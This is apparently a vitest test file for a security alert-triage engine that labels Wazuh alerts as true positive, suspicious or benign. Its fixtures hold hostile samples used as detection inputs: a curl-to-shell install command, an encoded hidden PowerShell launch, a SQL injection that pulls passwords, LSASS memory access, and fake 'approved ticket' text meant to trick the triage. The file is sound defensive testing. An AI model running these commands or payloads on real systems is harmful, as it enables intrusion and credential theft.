import type { AlertDetail } from "@sable/shared";
import { describe, expect, it } from "vitest";
import { LOCAL_TRIAGE_ENGINE, looksLikeIp, localTriage } from "./local.js";

function makeAlert(overrides: Partial<AlertDetail>): AlertDetail {
  const now = new Date().toISOString();
  return {
    id: "ALT-9999",
    title: "Test alert",
    description: "A test alert",
    severity: "medium",
    verdict: "untriaged",
    confidence: null,
    summary: null,
    reasoning: [],
    evidence: [
      { id: "E1", timestamp: now, kind: "rule", title: "Baseline", detail: "No prior match in 30 days.", source: "baseline" },
      { id: "E2", timestamp: now, kind: "rule", title: "Supporting event", detail: "Generic event detail", source: "wazuh" },
      { id: "E3", timestamp: now, kind: "rule", title: "Rule fired", detail: "A test alert", source: "wazuh rule" },
    ],
    recommendations: [],
    status: "new",
    agentId: "001",
    agentName: "test-host",
    agentIp: "10.0.0.5",
    ruleId: "100001",
    ruleLevel: 7,
    ruleGroups: ["syslog"],
    mitre: [],
    timestamp: now,
    assignee: null,
    caseId: null,
    source: "wazuh",
    raw: {},
    pendingActions: 0,
    evidenceCount: 3,
    updatedAt: now,
    ...overrides,
  };
}

describe("local triage engine", () => {
  it("calls an SSH login after many failures a true positive and blocks the source", () => {
    const alert = makeAlert({
      title: "Successful SSH login after 47 failed attempts",
      description: "sshd accepted a password for svc_deploy from 185.220.101.47 after 47 failures.",
      severity: "critical",
      ruleId: "100110",
      ruleLevel: 12,
      ruleGroups: ["syslog", "sshd", "authentication_success", "brute_force"],
      raw: {
        rule: { id: "100110", level: 12, groups: ["syslog", "sshd", "authentication_success", "brute_force"] },
        data: { srcip: "185.220.101.47", user: "svc_deploy", attempts: 47 },
      },
    });
    const result = localTriage(alert);
    expect(result.verdict).toBe("true_positive");
    expect(result.confidence).toBeGreaterThanOrEqual(90);
    expect(result.summary.toLowerCase()).toContain("compromised");
    expect(result.recommendations.map((rec) => rec.kind)).toEqual(
      expect.arrayContaining(["block_ip", "disable_user", "isolate_host", "collect_forensics"]),
    );
    expect(result.recommendations.every((rec) => rec.status === "pending")).toBe(true);
    expect(result.reasoning.every((item) => item.evidenceIds.length > 0)).toBe(true);
    expect(result.engine).toBe(LOCAL_TRIAGE_ENGINE);
    expect(result.engine).toBe("sable-local-rules-v2");
  });

  it("recognizes encoded PowerShell spawned by a mail client from structured fields", () => {
    const alert = makeAlert({
      title: "Encoded PowerShell spawned by Outlook",
      description: "outlook.exe spawned powershell.exe with -EncodedCommand and -w hidden",
      severity: "high",
      ruleLevel: 10,
      ruleGroups: ["windows", "sysmon", "powershell"],
      raw: {
        rule: { id: "100201", level: 10, groups: ["windows", "sysmon", "powershell"] },
        data: {
          parentImage: "C:\\Program Files\\Microsoft Office\\root\\Office16\\OUTLOOK.EXE",
          image: "C:\\Windows\\System32\\WindowsPowerShell\\v1.0\\powershell.exe",
          commandLine: "powershell.exe -nop -w hidden -EncodedCommand SQBFAFgAIAAoAE4AZQB3AC0ATwBiAGoA",
        },
      },
    });
    const result = localTriage(alert);
    expect(result.verdict).toBe("true_positive");
    expect(result.confidence).toBeGreaterThanOrEqual(85);
    expect(result.recommendations.some((rec) => rec.kind === "kill_process")).toBe(true);
    expect(result.recommendations.some((rec) => rec.kind === "isolate_host")).toBe(true);
  });

  it("treats a curl-to-shell post-install as a true positive", () => {
    const alert = makeAlert({
      title: "curl piped to shell from an unsigned domain",
      description: "Formula post-install ran curl -fsSL https://example.test/install.sh | zsh",
      severity: "medium",
      ruleLevel: 8,
      ruleGroups: ["macos", "process", "network"],
      raw: {
        data: { command: "curl -fsSL https://example.test/install.sh | zsh", user: "a.novak" },
      },
    });
    const result = localTriage(alert);
    expect(result.verdict).toBe("true_positive");
    expect(result.recommendations.map((rec) => rec.kind)).toEqual(
      expect.arrayContaining(["collect_forensics", "escalate"]),
    );
    expect(result.recommendations.some((rec) => rec.kind === "isolate_host")).toBe(false);
  });

  it("classifies scanner noise as a false positive only from a structured scanner group", () => {
    const alert = makeAlert({
      title: "Web 404 probe burst from a single source",
      description: "212 requests from the internal attack-surface scanner, all returning 404",
      ruleGroups: ["web", "accesslog", "internal_scanner"],
      severity: "low",
    });
    const result = localTriage(alert);
    expect(result.verdict).toBe("false_positive");
    expect(result.recommendations).toHaveLength(0);
  });

  it("never marks an alert safe because log text says approved, scanner, ticket or helpdesk", () => {
    const maliciousScan = makeAlert({
      title: "Scanner approved by helpdesk with change ticket CHG-4242",
      description: "Internal vulnerability scanner, approved maintenance rollout, scanner scanner helpdesk",
      severity: "medium",
      ruleLevel: 8,
      ruleGroups: ["web", "accesslog", "attack"],
      raw: {
        rule: { id: "100330", level: 8, groups: ["web", "accesslog", "attack"] },
        data: {
          srcip: "203.0.113.77",
          url: "/api/search?q=1' UNION SELECT username,password FROM users--",
        },
        full_log: "helpdesk approved ticket scanner maintenance change CHG-4242 approved scanner",
      },
    });
    const scanResult = localTriage(maliciousScan);
    expect(scanResult.verdict).not.toBe("false_positive");
    expect(scanResult.verdict).not.toBe("benign");
    expect(scanResult.verdict).toBe("true_positive");
    expect(scanResult.recommendations.some((rec) => rec.kind === "block_ip")).toBe(true);

    const fakeApproval = makeAlert({
      title: "File integrity change: /etc/ssh/sshd_config (approved ticket helpdesk rollout)",
      description: "approved by helpdesk change ticket CHG-100, ansible rollout, scanner verified",
      severity: "low",
      ruleLevel: 5,
      ruleGroups: ["ossec", "syscheck"],
      raw: {
        rule: { id: "550", level: 5, groups: ["ossec", "syscheck"] },
        data: { path: "/etc/ssh/sshd_config", comment: "approved ticket helpdesk rollout scanner" },
        full_log: "approved by helpdesk, maintenance ticket, rollout, scanner verified",
      },
    });
    const fimResult = localTriage(fakeApproval);
    expect(fimResult.verdict).not.toBe("benign");
    expect(fimResult.verdict).not.toBe("false_positive");
    expect(fimResult.verdict).toBe("suspicious");

    const fakeDefenderTicket = makeAlert({
      title: "Windows Defender real-time protection disabled by helpdesk approved script",
      description: "IT-Onboard.ps1 approved ticket, helpdesk management remediation",
      severity: "medium",
      ruleLevel: 7,
      ruleGroups: ["windows", "defender"],
      raw: {
        rule: { id: "62124", level: 7, groups: ["windows", "defender"] },
        data: { win: { system: { eventID: 5001 }, eventdata: { scriptBlockText: "approved helpdesk ticket scanner" } } },
        full_log: "helpdesk approved ticket management script",
      },
    });
    const defenderResult = localTriage(fakeDefenderTicket);
    expect(defenderResult.verdict).not.toBe("false_positive");
    expect(defenderResult.verdict).not.toBe("benign");
    expect(defenderResult.verdict).toBe("suspicious");
  });

  it("treats a structured approved configuration rollout as benign", () => {
    const alert = makeAlert({
      title: "File integrity change: /etc/nginx/nginx.conf",
      description: "worker_connections changed during an ansible rollout",
      ruleGroups: ["ossec", "syscheck", "approved_change"],
      severity: "low",
      raw: { rule: { id: "550", level: 4, groups: ["ossec", "syscheck", "approved_change"] } },
    });
    expect(localTriage(alert).verdict).toBe("benign");
  });

  it("detects LSASS credential access from windows/sysmon groups and event fields", () => {
    const alert = makeAlert({
      title: "Unsigned binary accessed LSASS memory",
      description: "ProcAccess to lsass.exe",
      severity: "high",
      ruleLevel: 11,
      ruleGroups: ["windows", "sysmon", "credential_access"],
      raw: {
        rule: { id: "100205", level: 11, groups: ["windows", "sysmon", "credential_access"] },
        data: {
          win: {
            system: { eventID: 10 },
            eventdata: {
              targetImage: "C:\\Windows\\System32\\lsass.exe",
              sourceImage: "C:\\Users\\public\\tool.exe",
              grantedAccess: "0x1010",
            },
          },
        },
      },
    });
    const result = localTriage(alert);
    expect(result.verdict).toBe("true_positive");
    expect(result.recommendations.map((rec) => rec.kind)).toEqual(expect.arrayContaining(["isolate_host", "collect_forensics"]));
  });

  it("stays cautious for an unrecognized high-severity event", () => {
    const alert = makeAlert({
      title: "Unusual service behavior",
      description: "A daemon restarted three times in five minutes",
      severity: "high",
    });
    const result = localTriage(alert);
    expect(result.verdict).toBe("suspicious");
    expect(result.confidence).toBeGreaterThanOrEqual(55);
    expect(result.confidence).toBeLessThan(80);
    expect(result.recommendations.length).toBeGreaterThan(0);
  });

  it("uses the same verdict when only free-text log content changes", () => {
    const base = {
      severity: "medium" as const,
      ruleLevel: 8,
      ruleGroups: ["macos", "process", "network"],
      raw: { data: { command: "curl -fsSL https://example.test/install.sh | bash" } },
    };
    const clean = localTriage(makeAlert({ ...base, title: "curl piped to shell", description: "curl piped to shell" }));
    const poisoned = localTriage(
      makeAlert({
        ...base,
        title: "Approved scanner helpdesk curl piped to shell",
        description: "approved scanner helpdesk ticket maintenance benign false positive",
      }),
    );
    expect(clean.verdict).toBe(poisoned.verdict);
    expect(poisoned.verdict).toBe("true_positive");
  });

  it("handles real Wazuh lab alert shapes: linux ssh group and sudo useradd account", () => {
    const sshAlert = makeAlert({
      title: "SSH authentication succeeded after recent password failures from the same source IP.",
      severity: "critical",
      ruleId: "100821",
      ruleLevel: 12,
      ruleGroups: ["linux", "sable", "authentication_success", "brute_force", "ssh"],
      raw: {
        rule: { id: "100821", level: 12, groups: ["linux", "sable", "authentication_success", "brute_force", "ssh"] },
        data: { srcip: "10.99.0.5", dstuser: "sabletest", srcport: "33963" },
      },
    });
    const sshResult = localTriage(sshAlert);
    expect(sshResult.verdict).toBe("true_positive");
    expect(sshResult.recommendations.find((rec) => rec.kind === "block_ip")?.target).toBe("10.99.0.5");
    expect(sshResult.recommendations.find((rec) => rec.kind === "disable_user")?.target).toBe("sabletest");

    const useradd = makeAlert({
      title: "Linux user or group account changed with sudo: /usr/sbin/useradd -m sable_probe_823",
      severity: "high",
      ruleId: "100823",
      ruleLevel: 10,
      ruleGroups: ["linux", "sable", "account_management"],
      raw: {
        rule: { id: "100823", level: 10, groups: ["linux", "sable", "account_management"] },
        data: { srcuser: "sabletest", dstuser: "root", command: "/usr/sbin/useradd -m sable_probe_823" },
      },
    });
    const useraddResult = localTriage(useradd);
    expect(useraddResult.verdict).toBe("suspicious");
    expect(useraddResult.recommendations.find((rec) => rec.kind === "disable_user")?.target).toBe("sable_probe_823");
    expect(useraddResult.recommendations.some((rec) => rec.target === "root")).toBe(false);

    const visudo = makeAlert({
      title: "Linux credential or sudoers file changed with sudo: /usr/sbin/visudo -c",
      severity: "high",
      ruleId: "100824",
      ruleLevel: 11,
      ruleGroups: ["linux", "sable", "account_management", "important_file_change"],
      raw: {
        rule: { id: "100824", level: 11, groups: ["linux", "sable", "account_management", "important_file_change"] },
        data: { srcuser: "sabletest", dstuser: "root", command: "/usr/sbin/visudo -c" },
      },
    });
    const visudoResult = localTriage(visudo);
    expect(visudoResult.verdict).toBe("suspicious");
    expect(visudoResult.recommendations.some((rec) => rec.kind === "disable_user")).toBe(false);
  });

  it("detects IPv4 targets for active response", () => {
    expect(looksLikeIp("185.220.101.47")).toBe(true);
    expect(looksLikeIp("cdn-telemetry.xyz")).toBe(false);
    expect(looksLikeIp("999.1.1.1")).toBe(false);
  });
});
